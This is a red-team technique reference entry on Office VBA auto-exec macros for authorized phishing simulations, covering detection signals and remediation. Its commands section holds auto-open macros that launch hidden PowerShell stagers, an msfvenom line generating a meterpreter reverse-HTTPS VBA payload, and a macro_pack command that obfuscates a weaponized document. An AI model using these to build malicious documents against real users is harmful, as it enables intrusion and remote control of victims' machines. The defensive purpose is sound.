---
id: EXE-VBA-MACRO
title: "Office VBA Macro Execution (Auto-Exec Document Macros)"
category: execution
attack: ["T1059.005"]
platforms: ["windows"]
tags: ["office", "macro", "phishing", "initial-access"]
tools: ["Microsoft Office (Word/Excel)", "msfvenom", "macro_pack", "EvilClippy"]
risk: high
---
# Office VBA Macro Execution (Auto-Exec Document Macros)

> **ATT&CK:** T1059.005 · **Category:** Execution · **Platforms:** windows · **OPSEC risk:** high

## Overview

Microsoft Office documents can embed VBA macros that run automatically on open through entry points like AutoOpen, Document_Open or Workbook_Open, which makes macro-enabled documents a long-standing initial-access and execution vector in authorized phishing simulations. The macro typically shells out with Shell or WScript.Shell.Run to launch a command or a PowerShell stager. This entry stays at a high level: engagement teams generate and obfuscate test documents with tooling rather than hand-writing full droppers.

## Commands

```bash
# Word auto-exec entry point (AutoOpen/Document_Open fire on open) that shells out via WScript.Shell, hidden window.
Sub AutoOpen()
  CreateObject("WScript.Shell").Run "<COMMAND>", 0, False
End Sub
# Excel auto-exec macro launching a hidden PowerShell stager with a Base64-encoded command.
Sub Workbook_Open()
  Shell "powershell -nop -w hidden -enc <BASE64>", vbHide
End Sub
# Generate a ready VBA macro body for an authorized test payload.
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<LHOST> LPORT=<LPORT> -f vba -o <OUTPUT>.vba
# Weaponize and obfuscate an Office document with the macro for authorized phishing simulations (-o obfuscate).
echo "<COMMAND>" | macro_pack.exe -t CMD -o -G <OUTPUT>.docm
```

## Detection & OPSEC

An Office application spawning a child process (winword.exe/excel.exe -> cmd.exe/powershell.exe/wscript.exe/mshta.exe) is the canonical signal, visible in Sysmon Event ID 1 / Security 4688 on the parent-child relationship. Office VBA AMSI (Office 365) scans macro code at runtime, Mark-of-the-Web is applied to internet-delivered documents, and ASR audit events surface attempts. This is LOUD: child-process spawning from Office is widely alerted, and modern Office blocks macros in files from the internet by default, so delivery increasingly needs container/archive tricks that themselves raise suspicion.

## Remediation

Keep Microsoft's default of blocking macros in files carrying Mark-of-the-Web, and enforce it with the Group Policy 'VBA Macro Notification Settings' (disable with notification, or allow only digitally signed macros from trusted publishers). Enable ASR rules 'Block all Office applications from creating child processes' and 'Block Win32 API calls from Office macros', use Protected View, allowlist and sign only vetted internal macros, and run user-awareness training. Where macros are not needed, disable VBA entirely via policy.

## References

- https://attack.mitre.org/techniques/T1059/005/
- https://learn.microsoft.com/en-us/deployoffice/security/internet-macros-blocked

